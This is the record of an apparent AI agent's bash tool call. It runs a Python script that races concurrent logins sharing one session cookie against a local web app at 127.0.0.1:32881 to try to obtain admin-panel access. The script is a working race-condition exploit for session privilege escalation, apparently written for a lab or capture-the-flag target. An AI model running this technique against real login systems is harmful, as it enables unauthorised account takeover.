# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"同 cookie 并发: test:test 成功登录 + admin 错密码登录竞态, 随后测 admin_panel","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, threading, time, re\n\ndef recv_all(s, wait=1.5):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\n\ndef login(u, p, cookie=None):\n    body = f\"username={u}\u0026password={p}\"\n    h = f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\n\"\n    if cookie: h += f\"Cookie: session={cookie}\\r\\n\"\n    h += f\"Content-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\"\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=10)\n    s.sendall(h.encode())\n    d = recv_all(s)\n    s.close()\n    m = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", d)\n    return (m.group(1).decode() if m else None), d\n\n\ndef admin_check(cookie):\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=10)\n    s.sendall(f\"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={cookie}\\r\\n\\r\\n\".encode())\n    d = recv_all(s)\n    s.close()\n    return b\"errorModal\" not in d and len(d.split(b\"\\r\\n\\r\\n\",1)[-1]) \u003e 4000\n\n# get anon cookie\n_, r = login(\"test\", \"wrongpw1\")\nbase = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", r).group(1).decode()\nprint(\"base cookie:\", base[:15])\n\nhits = 0\nfor rnd in range(15):\n    results = {}\n    barrier = threading.Barrier(2)\n    def run(key, u, p):\n        barrier.wait()\n        results[key] = login(u, p, cookie=base)\n    t1 = threading.Thread(target=run, args=(\"t\",\"test\",\"test\"))\n    t2 = threading.Thread(target=run, args=(\"a\",\"admin\",\"wrongpw9\"))\n    t1.start(); t2.start(); t1.join(); t2.join()\n    # check every resulting cookie\n    for k,(ck,d) in results.items():\n        if ck and admin_check(ck):\n            print(f\"round {rnd}: HIT with cookie from {k}: {ck}\")\n            print(d[:300])\n            hits += 1\n    # also base cookie\n    if admin_check(base):\n        print(f\"round {rnd}: HIT base cookie\")\n        hits += 1\n    else:\n        base = results[\"t\"][0] or base\nprint(f\"total hits: {hits}/15\")\nEOF","timeout":90},"identifier":"same_cookie_dual_login"}
```

